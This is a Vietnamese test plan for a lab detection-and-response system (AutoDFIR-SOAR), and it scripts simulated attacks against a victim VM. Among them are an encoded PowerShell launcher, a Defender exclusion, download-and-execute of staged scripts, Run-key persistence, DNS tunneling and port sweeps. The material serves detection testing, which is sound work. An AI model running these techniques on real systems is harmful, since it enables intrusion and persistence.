# Phương pháp & Kịch bản Kiểm thử (AutoDFIR-SOAR)

Tài liệu này mô tả bộ kịch bản kiểm thử chuẩn hóa qua **4 giai đoạn đánh giá** của hệ thống AutoDFIR-SOAR: (1) Kiểm chứng luồng Active Response & Live DFIR End-to-End, (2) Kiểm chứng phân tách Firewall VLAN/SPAN & tích hợp NIDS -> SIEM, (3) Thực nghiệm định lượng với bộ **6 kịch bản tấn công** (bao gồm **Atomic Red Team**) kết hợp **10 vòng lưu lượng nền hợp lệ (Benign Baseline)**, và (4) Kiểm chứng tinh chỉnh ruleset, **0% YARA False Positive**, Kill Chain 3 bước không marker và fallback tiến trình sống ngắn.

---

## 1. Giai đoạn 1 — Kiểm thử Luồng SOAR & Live DFIR End-to-End (`Rule 100100`)

### 1.1. Kích hoạt kịch bản PowerShell mã hóa vô hại (`WIN10-VICTIM`)

Thực thi một tiến trình `powershell.exe` sử dụng `-EncodedCommand` (UTF-16LE Base64 của lệnh `$AutoDfirMarker = "AUTODFIR_SMOKE_TEST_MARKER_2026"; Write-Output "Marker loaded in PID $PID"; Start-Sleep -Seconds 35`):

```powershell
powershell.exe -NoProfile -EncodedCommand JABBAHUAdABvAEQAZgBpAHIATQBhAHIAawBlAHIAIAA9ACAAIgBBAFUAVABPAEQARgBJAFIAXwBTAE0ATwBLAEUAXwBUAEUAUwBUAF8ATQBBAFIASwBFAFIAXwAyADAAMgA2ACIAOwAgAFcAcgBpAHQAZQAtAE8AdQB0AHAAdQB0ACAAIgBNAGEAcgBrAGUAcgAgAGwAbwBhAGQAZQBkACAAaQBuACAAUABJAEQAIAAkAFAASQBEACIAOwAgAFMAdABhAHIAdAAtAFMAbABlAGUAcAAgAC0AUwBlAGMAbwBuAGQAcwAgADMANQA=
```

Chuỗi marker chỉ tồn tại trong vùng nhớ sau khi tiến trình giải mã Base64 (`Start-Sleep -Seconds 35` giữ tiến trình sống đủ lâu cho `procdump64.exe` thu thập RAM).

### 1.2. Tiêu chí xác minh & khôi phục

1. **SIEM Alert:** `Rule 100100` (`level 12`, `T1059.001`) xuất hiện trong `/var/ossec/logs/alerts/alerts.json` với đúng `PID`.
2. **Selective Containment:** `ping 8.8.8.8 -n 2` trên `WIN10-VICTIM` báo `General failure`, trong khi `Test-NetConnection 192.168.99.10 -Port 8000` trả về `TcpTestSucceeded : True`.
3. **Thu thập Chứng cứ:** Gói `.zip` trong `C:\DFIR_Staging\` chứa đủ `proc_<PID>.dmp`, `alert.json`, `processes.csv`, `network_connections.csv`, `registry_run_keys.txt`, `prefetch_list.csv`, tối đa `20` tệp `.pf` và `triage_summary.txt`.
4. **Chain of Custody & YARA:** `/var/dfir_evidence/Case_*/custody_metadata.json` ghi nhận `"integrity_status": "VERIFIED"` và khớp rule `AutoDFIR_Smoke_Test_Marker` trên `proc_<PID>.dmp`.
5. **Cảnh báo Telegram:** `telegram_status` trả về `"sent"`.
6. **Khôi phục mạng sau kiểm thử:**

```powershell
powershell.exe -ExecutionPolicy Bypass -File C:\DFIR_Tools\dfir-unisolate.ps1
```

---

## 2. Giai đoạn 2 — Kiểm thử Phân tách VLAN, SPAN Port & Tích hợp NIDS -> SIEM

Thực thi từ `WIN10-VICTIM` (`192.168.10.10`):

```powershell
# 1. Xác minh Firewall ACL pfSense (VLAN 10 -> SOC_VLAN99 192.168.99.10)
Test-NetConnection 192.168.99.10 -Port 1514 | Select-Object RemotePort, TcpTestSucceeded
Test-NetConnection 192.168.99.10 -Port 8000 | Select-Object RemotePort, TcpTestSucceeded
Test-NetConnection 192.168.99.10 -Port 22   | Select-Object RemotePort, TcpTestSucceeded
Test-NetConnection 192.168.99.10 -Port 443  | Select-Object RemotePort, TcpTestSucceeded

# 2. Kích hoạt mẫu ET Open (SID 2008983 BlackSun & SID 2024364 Nmap) và Custom Suricata (9000001-9000003)
curl.exe -s -A "BlackSun" "http://example.com" | Out-Null
curl.exe -s -A "Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)" "http://example.com" | Out-Null
curl.exe -s "http://httpbin.org/get?res=uid=0(root)" | Out-Null
Invoke-WebRequest -Uri "http://example.com" -UseBasicParsing | Select-Object StatusCode
1..30 | ForEach-Object { $c = New-Object System.Net.Sockets.TcpClient; $null = $c.BeginConnect("192.168.99.10", (3000 + $_), $null, $null) }
```

*(Lưu ý: dùng `httpbin.org/get?res=uid=0(root)` từ `$EXTERNAL_NET` thay thế cho `testmynids.org` do tên miền này hiện là parked domain.)*

---

## 3. Giai đoạn 3 — Thực nghiệm Định lượng Đa tầng, Atomic Red Team & Benign Baseline

### 3.1. Chuẩn bị Atomic Red Team (`WIN10-VICTIM`) & Staging Server Vô hại (Windows Host)

- **Cài đặt Atomic Red Team** (`C:\AtomicRedTeam`, PowerShell Administrator):

```powershell
Set-ExecutionPolicy -Scope Process -ExecutionPolicy Bypass -Force
Add-MpPreference -ExclusionPath "C:\AtomicRedTeam"
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
IEX (IWR 'https://raw.githubusercontent.com/redcanaryco/invoke-atomicredteam/master/install-atomicredteam.ps1' -UseBasicParsing)
Install-AtomicRedTeam -getAtomics -Force
```

- **Staging Server nội bộ qua VirtualBox NAT (`10.0.2.2`):** Vì `10.0.2.2` nằm ngoài `HOME_NET`, Suricata nhận diện lưu lượng từ `WIN10-VICTIM` tới `10.0.2.2` là `$EXTERNAL_NET` và `Raw IPv4 Host` mà không phụ thuộc máy chủ Internet ngoài:

```powershell
$stageDir = Join-Path $env:TEMP "autodfir_m5_stage"
New-Item -ItemType Directory -Path $stageDir -Force | Out-Null
@'
$AutoDfirMarker = "AUTODFIR_SMOKE_TEST_MARKER_2026"
Write-Output "Staging payload executed in PID $PID"
Start-Sleep -Seconds 35
'@ | Set-Content -Path (Join-Path $stageDir "stage.ps1") -Encoding ASCII

# HTTP Staging Server (port 8080)
python -m http.server 8080 --bind 127.0.0.1 --directory $stageDir

# TLS Non-Standard Listener (port 4443, chỉ chạy cho Kịch bản 5)
$openssl = "C:\Program Files\Git\usr\bin\openssl.exe"
& $openssl req -x509 -newkey rsa:2048 -keyout "$stageDir\key.pem" -out "$stageDir\cert.pem" -days 1 -nodes -subj "/CN=m5-c2-sim.local"
python -c "import ssl, socket; ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER); ctx.load_cert_chain(r'$stageDir\cert.pem', r'$stageDir\key.pem'); s = socket.socket(); s.bind(('127.0.0.1', 4443)); s.listen(5); [c.close() for c, _ in iter(lambda: (ctx.wrap_socket(s.accept()[0], server_side=True), None), None)]"
```

### 3.2. Bộ 6 Kịch bản Tấn công Chuẩn hóa (`WIN10-VICTIM`)

Sau mỗi kịch bản kích hoạt Active Response (`100100` hoặc `100300`), chạy `C:\DFIR_Tools\dfir-unisolate.ps1` trước khi chuyển sang kịch bản kế tiếp.

1. **Kịch bản 1 — Hồi quy `100100` (`T1059.001`):** Chạy lại lệnh `-EncodedCommand` tại Mục 1.1 để kiểm chứng luồng Active Response qua pfSense VLAN.
2. **Kịch bản 2 — Tương quan Đa nguồn `100300` (`T1105`, `T1059.001`):** Tải payload qua `Invoke-WebRequest` từ `10.0.2.2:8080` và giữ tiến trình sống `35 giây` để hội tụ NIDS + Sysmon:

```powershell
powershell.exe -NoProfile -Command '$r = Invoke-WebRequest -Uri "http://10.0.2.2:8080/stage.ps1" -UseBasicParsing; $AutoDfirMarker = "AUTODFIR_SMOKE_TEST_MARKER_2026"; $s = "Start-BitsTransfer CurrentVersion\Run"; Write-Output "Correlated PID: $PID"; Start-Sleep -Seconds 35'
```

3. **Kịch bản 3 — Trinh sát TCP SYN & SMB `445` (`T1046`, `T1021.002`):** Kích hoạt Suricata `9000003` và `9000007` (SIEM-only, không cô lập):

```powershell
1..25 | ForEach-Object { $c = New-Object System.Net.Sockets.TcpClient; $null = $c.BeginConnect("192.168.99.10", (3100 + $_), $null, $null) }
Start-Sleep -Seconds 2
1..12 | ForEach-Object { $c = New-Object System.Net.Sockets.TcpClient; $null = $c.BeginConnect("192.168.99.10", 445, $null, $null); Start-Sleep -Milliseconds 100 }
```

4. **Kịch bản 4 — DNS Tunneling Subdomain dài (`T1071.004`):** Kích hoạt `9000005` (`100206`):

```powershell
$sub = "aGVsbG9hdXRvZGZpcnNvdXJjZXR1bm5lbHRlc3QyMDI2MTIxMzE1MDAwMA"
Resolve-DnsName -Name "$sub.example.com" -Server 8.8.8.8 -ErrorAction SilentlyContinue
```

5. **Kịch bản 5 — Kết nối TLS trên cổng phi tiêu chuẩn `4443` (`T1573.002`):** Kích hoạt `9000008` (`100208`):

```powershell
curl.exe -k -s --max-time 5 "https://10.0.2.2:4443/"
```

6. **Kịch bản 6 — Atomic Red Team Persistence (`T1547.001`):** Kích hoạt `100103` (`level 8`), sau đó dọn sạch bằng `-Cleanup`:

```powershell
Import-Module "C:\AtomicRedTeam\invoke-atomicredteam\Invoke-AtomicRedTeam.psd1" -Force
Invoke-AtomicTest T1547.001 -TestNumbers 1
Start-Sleep -Seconds 5
Invoke-AtomicTest T1547.001 -TestNumbers 1 -Cleanup
```

### 3.3. Kịch bản Lưu lượng Nền Hợp lệ (Benign Baseline — 10 vòng)

Chạy trên `WIN10-VICTIM` để đo **False Positive Rate (FPR)** và **False Containment Rate**:

```powershell
$benignDomains = @("example.com", "microsoft.com", "ubuntu.com", "github.com")
1..10 | ForEach-Object {
    Get-Process | Select-Object -First 5 | Out-Null
    Get-Service WazuhSvc | Out-Null
    ipconfig | Out-Null
    whoami | Out-Null
    foreach ($d in $benignDomains) { Resolve-DnsName -Name $d -ErrorAction SilentlyContinue | Out-Null }
    Start-Process -FilePath "curl.exe" -ArgumentList "-s -o NUL http://example.com" -Wait -NoNewWindow
    Start-Sleep -Seconds 60
}
```

### 3.4. Trích xuất Bằng chứng & Tổng hợp Chỉ số Tự động

Trên `Ubuntu-Wazuh-SOC` (dùng `jq -R -c 'fromjson? | ...'` để bỏ qua an toàn các dòng log dở dang nếu có):

```bash
mkdir -p /tmp/eval_out
sudo awk '$0 >= "{\"timestamp\":\"2026-12-13"' /var/log/suricata/eve.json | grep '"event_type":"alert"' | jq -R -c 'fromjson? | select(type=="object")' > /tmp/eval_out/eve_m5.jsonl
sudo grep -a "2026-12-13" /var/ossec/logs/alerts/alerts.json | jq -R -c 'fromjson? | select(type=="object")' > /tmp/eval_out/wazuh_m5.jsonl
for d in /var/dfir_evidence/Case_*; do [ -f "$d/custody_metadata.json" ] && cp "$d/custody_metadata.json" "/tmp/eval_out/custody_$(basename "$d").json"; done
{ echo "=== RESOURCES ==="; free -h; df -h /; echo "=== SERVICES ==="; systemctl is-active wazuh-indexer wazuh-manager suricata dfir-receiver span-nic-setup; } > /tmp/eval_out/resources_m5.txt
```

Trên máy Host Windows, chạy công cụ tổng hợp định lượng [eval_metrics.py](scripts/eval_metrics.py):

```powershell
python docs/scripts/eval_metrics.py --evidence-dir evidence/evaluation
```

---

## 4. Giai đoạn 4 — Kiểm chứng Tinh chỉnh Ruleset, Kill Chain 3 Bước & Fallback

Áp dụng sau khi triển khai bộ luật tinh chỉnh (`suricata-rules/local.rules` `rev:2`, `wazuh-configs/rules/local_rules.xml`, `dfir-server/yara-rules/rules.yar`) lên `Ubuntu-Wazuh-SOC` và kiểm tra cú pháp (`suricata -T`, `wazuh-analysisd -t`, `GET /health`).

### 4.1. Bài A — Kiểm chứng `0%` YARA False Positive trên PowerShell Sạch

Trên `WIN10-VICTIM`, dump một tiến trình `powershell.exe` sạch (`-NoProfile -NonInteractive`), chuyển về `/tmp/clean_ps.dmp` trên `Ubuntu-Wazuh-SOC` và quét bằng `rules.yar`:

```powershell
$p = Start-Process powershell.exe -ArgumentList "-NoProfile","-NonInteractive","-Command","Start-Sleep -Seconds 60" -NoNewWindow -PassThru
Start-Sleep -Seconds 2
C:\DFIR_Tools\procdump64.exe -accepteula -ma $p.Id C:\DFIR_Staging\clean_ps.dmp
Stop-Process -Id $p.Id -Force -ErrorAction SilentlyContinue
```

```bash
/opt/dfir-server/venv/bin/python -c 'import yara; r=yara.compile("/opt/dfir-server/yara-rules/rules.yar"); m=r.match("/tmp/clean_ps.dmp"); print("CLEAN_PS_YARA_MATCHES:", [x.rule for x in m])'
```

*(Tiêu chí đạt: `CLEAN_PS_YARA_MATCHES: []`.)*

### 4.2. Bài B — Kill Chain 3 Bước (Không Dùng `AUTODFIR_SMOKE_TEST_MARKER_2026`)

Trên Windows Host, phục vụ `kc.ps1` qua HTTP cổng `8080` (`127.0.0.1`), không chứa chuỗi Smoke Marker:

```powershell
$stageDir = Join-Path $env:TEMP "autodfir_m5_stage"
New-Item -ItemType Directory -Path $stageDir -Force | Out-Null
@'
$psMem = "New-Object Net.WebClient; .DownloadString(; Invoke-WebRequest -Uri; REG ADD CurrentVersion\Run"
reg.exe add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "AutoDFIR_KC" /t REG_SZ /d "calc.exe" /f | Out-Null
reg.exe delete "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "AutoDFIR_KC" /f | Out-Null
1..25 | ForEach-Object { $c = New-Object System.Net.Sockets.TcpClient; $null = $c.BeginConnect("192.168.99.10", (3200 + $_), $null, $null) }
Write-Output "KillChain PID: $PID"
Start-Sleep -Seconds 35
Write-Output "KillChain Done len=$($psMem.Length)"
'@ | Set-Content -Path (Join-Path $stageDir "kc.ps1") -Encoding ASCII
python -m http.server 8080 --bind 127.0.0.1 --directory $stageDir
```

Trên `WIN10-VICTIM`, chạy 2 bước cách nhau `3 giây`, chờ `~40 giây` kiểm tra cô lập/Telegram rồi gọi `dfir-unisolate.ps1`:

```powershell
Invoke-WebRequest -Uri http://10.0.2.2:8080/kc.ps1 -OutFile C:\DFIR_Staging\kc.ps1 -UseBasicParsing
Start-Sleep -Seconds 3
powershell.exe -NoProfile -ExecutionPolicy Bypass -Command 'Invoke-WebRequest -Uri http://10.0.2.2:8080/kc.ps1 -UseBasicParsing | Out-Null; & C:\DFIR_Staging\kc.ps1'
```

### 4.3. Bài C — Fallback Tiến trình Sống Ngắn (`< 200 ms`)

Chạy một lệnh PowerShell mã hóa không có `Start-Sleep` trên `WIN10-VICTIM`, chờ `~25 giây` rồi gọi `dfir-unisolate.ps1`:

```powershell
powershell.exe -NoProfile -EncodedCommand VwByAGkAdABlAC0ATwB1AHQAcAB1AHQAIAAiAFMAaABvAHIAdAAtAGwAaQB2AGUAZAAgAFAASQBEACAAJABQAEkARAAiAA==
```

*(Tiêu chí đạt: `Rule 100100` kích hoạt, `triage_summary.txt` ghi `PROCESS_EXITED`, vẫn thu đủ `26` tệp hiện vật còn lại, `SHA-256 VERIFIED`, Telegram `sent`.)*

### 4.4. Bài D — Đối chứng Trước vs. Sau Tinh chỉnh (`100101` & `SID 9000003 rev:2`)

Ghi mốc UTC `D_START` trên `Ubuntu-Wazuh-SOC`, sau đó chạy trên `WIN10-VICTIM`:

```powershell
1..10 | ForEach-Object { Start-Process -FilePath "curl.exe" -ArgumentList "-s -o NUL http://example.com" -Wait -NoNewWindow }
1..25 | ForEach-Object { $c = New-Object System.Net.Sockets.TcpClient; $null = $c.BeginConnect("example.com", 443, $null, $null) }
Start-Sleep -Seconds 5
1..25 | ForEach-Object { $c = New-Object System.Net.Sockets.TcpClient; $null = $c.BeginConnect("192.168.99.10", (3300 + $_), $null, $null) }
```

*(Tiêu chí đạt: `0` cảnh báo `100101` từ `10` lượt `curl.exe`, `0` cảnh báo `9000003` từ `25` kết nối `example.com:443`, và cảnh báo `9000003 rev:2` bình thường với đợt quét nội bộ `192.168.99.10`.)*

### 4.5. Trích xuất Bằng chứng Giai đoạn 4

Trên `Ubuntu-Wazuh-SOC` (với `TUNE_START` và `D_START` đã ghi nhận):

```bash
rm -rf /tmp/tune_ev && mkdir -p /tmp/tune_ev
printf "TUNE_START=%s\nD_START=%s\n" "$TUNE_START" "$D_START" > /tmp/tune_ev/timestamps.txt
sudo jq -R -c --arg s "$TUNE_START" 'fromjson? | select(type=="object" and .event_type=="alert" and (.timestamp? // "") >= $s)' /var/log/suricata/eve.json > /tmp/tune_ev/eve_tune.jsonl
sudo jq -R -c --arg s "$TUNE_START" 'fromjson? | select(type=="object" and (.timestamp? // "") >= $s)' /var/ossec/logs/alerts/alerts.json > /tmp/tune_ev/wazuh_tune.jsonl
for d in $(find /var/dfir_evidence -maxdepth 1 -type d -name 'Case_*' -mmin -60 | sort); do
  b=$(basename "$d")
  cp "$d/custody_metadata.json" "/tmp/tune_ev/custody_${b}.json"
  [ -f "$d/extracted/triage_summary.txt" ] && cp "$d/extracted/triage_summary.txt" "/tmp/tune_ev/summary_${b}.txt"
done
/opt/dfir-server/venv/bin/python -c 'import yara; r=yara.compile("/opt/dfir-server/yara-rules/rules.yar"); m=r.match("/tmp/clean_ps.dmp"); print("CLEAN_PS_YARA_MATCHES:", [x.rule for x in m])' > /tmp/tune_ev/clean_ps_yara.txt
```

Sao chép toàn bộ nội dung `/tmp/tune_ev/` về `evidence/tuning_validation/` trên máy Host để lưu trữ và đối chiếu báo cáo.
